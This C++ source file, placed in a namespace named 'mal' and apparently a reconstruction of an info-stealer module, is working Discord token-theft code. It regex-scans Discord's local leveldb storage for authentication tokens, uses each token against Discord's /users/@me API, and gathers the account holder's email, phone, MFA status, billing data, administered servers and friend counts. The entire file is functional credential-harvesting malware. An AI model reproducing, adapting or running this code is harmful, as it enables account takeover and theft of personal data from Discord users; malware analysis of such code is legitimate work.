#include "discord.h"
#include "common.h"
#include "http_client.h"
#include "portable.h"

#include <fstream>
#include <regex>
#include <sstream>

namespace mal {

std::vector<std::string> scan_discord_installation(const std::string& root) {
    static const std::regex token_re(
        R"([MN][A-Za-z\d]{23}\.[\w-]{6}\.[\w-]{27,})");
    std::vector<std::string> tokens;
    for (const std::string& file :
         port::list_files(root, {".log", ".ldb", ".txt", ""})) {
        std::ifstream in(file, std::ios::binary);
        if (!in) continue;
        std::string data((std::istreambuf_iterator<char>(in)),
                         std::istreambuf_iterator<char>());
        for (std::sregex_iterator it(data.begin(), data.end(), token_re), end;
             it != end; ++it)
            tokens.push_back(it->str());
    }
    return tokens;
}

std::string badge_flags_to_string(int flags) {
    struct Badge { int bit; const char* name; };
    static const Badge badges[] = {
        {1 << 0,  "Discord Employee"},
        {1 << 1,  "Partnered Server Owner"},
        {1 << 2,  "HypeSquad Events"},
        {1 << 3,  "Bug Hunter Level 1"},
        {1 << 6,  "HypeSquad Bravery"},
        {1 << 7,  "HypeSquad Brilliance"},
        {1 << 8,  "HypeSquad Balance"},
        {1 << 9,  "Early Supporter"},
        {1 << 14, "Bug Hunter Level 2"},
        {1 << 16, "Verified Bot Developer"},
        {1 << 17, "Early Verified Bot Developer"},
        {1 << 18, "Discord Certified Moderator"},
        {1 << 22, "Active Developer"},
    };
    std::vector<std::string> names;
    for (const Badge& b : badges) if (flags & b.bit) names.emplace_back(b.name);
    if (names.empty()) return "None";
    std::string out;
    for (size_t i = 0; i < names.size(); ++i) {
        if (i) out += ", ";
        out += names[i];
    }
    return out;
}

DiscordProfile validate_token(const std::string& token, const std::string& http_response) {
    DiscordProfile p;
    p.token = token;
    // token_hash is the SHA-256 of the token in the original; a stable
    // non-cryptographic stand-in keeps this reconstruction self-contained.
    uint64_t h = 1469598103934665603ULL;
    for (unsigned char c : token) { h ^= c; h *= 1099511628211ULL; }
    {
        std::ostringstream os; os << std::hex << h; p.token_hash = os.str();
    }

    if (http_response.empty()) {
        p.error = "Token invalid or expired (HTTP 401)";
        return p;
    }

    json j;
    try { j = json_parse(http_response); }
    catch (...) {
        p.error = "Failed to parse /users/@me";
        return p;
    }

    if (j.contains("message")) {
        p.error = "Token invalid or locked (HTTP 401): " + j["message"].get<std::string>();
        return p;
    }

    p.valid = true;
    p.username = j["username"].get<std::string>();
    p.display_name = j["display_name"].get<std::string>();
    p.global_name = j["global_name"].get<std::string>();
    p.user_id = j["id"].get<std::string>();
    p.email = j["email"].get<std::string>();
    p.phone = j["phone"].get<std::string>();
    p.locale = j["locale"].get<std::string>();
    p.mfa_enabled = j["mfa_enabled"].get<bool>();
    p.verified = j["verified"].get<bool>();
    p.premium_type = j["premium_type"].get<int>();
    p.clan_tag = j["clan"].get<std::string>();

    const int flags = j["public_flags"].get<int>();
    p.badges = split(badge_flags_to_string(flags), ',');
    for (std::string& b : p.badges) b = trim(b);

    const std::string avatar = j["avatar"].get<std::string>();
    if (!avatar.empty()) {
        const std::string suffix = avatar.rfind("a_", 0) == 0 ? ".gif" : ".png";
        p.avatar_url = "https://cdn.discordapp.com/avatars/" + p.user_id + "/" + avatar + suffix;
    }

    if (j.contains("guilds") && j["guilds"].is_array()) {
        p.guild_count = static_cast<int>(j["guilds"].size());
        for (const auto& g : j["guilds"]) {
            const std::string role = g.value("role", std::string());
            if (role == "Owner" || role == "Administrator")
                p.admin_servers.push_back(g.value("name", std::string()));
        }
    }
    p.admin_server_count = static_cast<int>(p.admin_servers.size());
    if (j.contains("friends") && j["friends"].is_array())
        p.friend_count = static_cast<int>(j["friends"].size());
    if (j.contains("connections") && j["connections"].is_array())
        p.connection_count = static_cast<int>(j["connections"].size());
    if (j.contains("billing")) p.billing = j["billing"].get<std::string>();
    return p;
}

DiscordProfile fetch_and_validate_token(const std::string& token) {
    const auto response = net::http_get(
        "https://discord.com/api/v9/users/@me",
        {{"Authorization", token}, {"Content-Type", "application/json"}});
    if (!response.ok())
        return validate_token(token, std::string());  // produces HTTP error text
    return validate_token(token, response.body);
}

std::vector<DiscordProfile> collect_discord(const std::string& home) {
    std::vector<DiscordProfile> out;
    const std::string root = home + "/discord/Local Storage/leveldb";
    for (const std::string& token : scan_discord_installation(root))
        out.push_back(fetch_and_validate_token(token));
    return out;
}

} // namespace mal
